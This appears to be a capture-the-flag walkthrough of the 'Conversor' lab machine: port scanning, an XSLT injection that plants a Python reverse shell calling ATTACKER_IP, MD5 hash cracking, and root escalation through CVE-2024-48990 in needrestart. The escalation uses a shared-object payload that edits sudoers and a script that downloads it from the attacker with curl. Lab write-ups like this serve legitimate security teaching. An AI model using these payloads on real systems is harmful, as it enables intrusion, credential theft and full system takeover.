### 1. Port enumeration

We enumerate the open ports on the target system to identify potential attack vectors.

```bash
nmap -p22,80 -Pn -sSVC -n --min-rate 5000 10.10.11.92 -oN scan -vvv
```

Output:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://conversor.htb/
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: Host: conversor.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

On port 80 (HTTP) we find the domain `conversor.htb`, which we add to the `/etc/hosts` file.

### 2. Port 80 / HTTP enumeration

While enumerating the **HTTP service (port 80)** we identify a web application called **Conversor**, whose main feature is converting **XML + XSLT files to HTML**.

Accessing the `/about` route, the application lets us **download the project's full source code**, which is a **critical information leak**.

### 3. Source code analysis

Reviewing the main file (`app.py`) we identify the following relevant points:

- **Tech stack:** Flask (Python), SQLite and the **lxml.etree** library to process XML and XSLT.
- **Authentication:** passwords are stored using **MD5**, an obsolete and insecure algorithm, with no brute-force protection.

#### Critical point: the `/convert` function

The main vulnerability is in the function:

```python
@app.route('/convert', methods=['POST'])
def convert():
```

Here the application accepts user-supplied **XML** and **XSLT** files and processes them with **lxml.etree.XSLT**, but **does not validate or filter the XSLT content**. While the XML has some protections (`resolve_entities=False`, `no_network=True`), the XSLT file has no validation at all.

#### Vulnerability: XSLT Injection

Because the XSLT is not validated, we can abuse dangerous features such as `document()`, file system access and, depending on the environment, command execution. This is documented in PayloadsAllTheThings as **XSLT Injection**.

#### Key information in `install.md`

The `install.md` file reveals a **cron job** that runs every minute as the `www-data` user:

```bash
* * * * * www-data for f in /var/www/conversor.htb/scripts/*.py; do python3 "$f"; done
```

### 4. Exploitation

#### Step 1: Crafting the malicious XSLT

Since the application doesn't validate the XSLT content, we abuse EXSLT extensions to **write arbitrary files on the system**. First we create a valid XML:

```xml
<?xml version="1.0"?>
<test>hola</test>
```

The following XSLT uses `exploit:document` to write a malicious Python script into `/var/www/conversor.htb/scripts/`, the directory the cron runs every minute as `www-data`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
                xmlns:exploit="http://exslt.org/common"
                extension-element-prefixes="exploit"
                version="1.0">
  <xsl:template match="/">
    <html>
      <body>
        <exploit:document href="/var/www/conversor.htb/scripts/bda.py" method="text">
#!/usr/bin/env python3
import socket, subprocess, os
IP = "ATTACKER_IP"
PORT = 9001
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((IP, PORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/bash", "-i"])
        </exploit:document>
        reverse shell upload success!
      </body>
    </html>
  </xsl:template>
</xsl:stylesheet>
```

#### Step 2: Getting the reverse shell

Once the XML and XSLT are submitted through the converter, the cron automatically runs the Python script. On the attacker machine we start a listener:

```bash
rlwrap nc -lvnp 9001
```

Result:

```
Listening on 0.0.0.0 9001
Connection received on 10.10.11.92 42260
www-data@conversor:~$
```

We get a shell as `www-data`.

### 5. Accessing credentials

From the shell we access the SQLite database at `/var/www/conversor.htb/instance/users.db` and extract the hash of the user `fismathack`:

```
fismathack:5b5c3ac3a1c897c94caad48e6c71fdec
```

Cracking the MD5 hash gives the password `Keepmesafeandwarm`.

### 6. SSH access

We verify the credentials and log in over SSH:

```bash
nxc ssh conversor.htb -u fismathack -p Keepmesafeandwarm
```

```
[+] fismathack:Keepmesafeandwarm  Linux - Shell access!
```

We obtain the user flag.

### 7. Privilege escalation

We run `sudo -l`:

```
User fismathack may run the following commands on conversor:
    (ALL : ALL) NOPASSWD: /usr/sbin/needrestart
```

We can run **needrestart as root without a password**. We identify the version:

```bash
sudo /usr/sbin/needrestart -v
# needrestart v3.7
```

**needrestart 3.7** is vulnerable to **CVE-2024-48990**, which allows escalation to root by hijacking Python's import mechanism via `PYTHONPATH` and a malicious shared object.

#### Payload (shared object)

```c
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>
static void a() __attribute__((constructor));
void a() {
    if(geteuid() == 0) {
        setuid(0); setgid(0);
        const char *shell =
            "cp /bin/sh /tmp/poc; chmod u+s /tmp/poc; "
            "grep -qxF 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' /etc/sudoers || "
            "echo 'ALL ALL=(ALL) NOPASSWD: /tmp/poc' >> /etc/sudoers";
        system(shell);
    }
}
```

Compile it:

```bash
gcc -shared -fPIC -o __init__.so lib.c
```

#### Preparing the exploit on the victim

```bash
#!/bin/bash
set -e
cd /tmp
mkdir -p malicious/importlib
curl http://<ATTACKER_IP>:8000/__init__.so -o /tmp/malicious/importlib/__init__.so
cat << 'EOF' > /tmp/malicious/e.py
import time, os
while True:
    try:
        import importlib
    except:
        pass
    if os.path.exists("/tmp/poc"):
        print("Got shell!")
        os.system("sudo /tmp/poc -p")
        break
    time.sleep(1)
EOF
cd /tmp/malicious
PYTHONPATH="$PWD" python3 e.py 2>/dev/null
```

#### Running it

On the attacker machine we serve the `.so`:

```bash
python3 -m http.server 8000
```

On the victim we run `runner.sh` and, in another terminal, trigger needrestart:

```bash
sudo /usr/sbin/needrestart
```

### 8. Getting root

```
Got shell!
whoami
root
```

We obtain the root flag, completing the Conversor machine.
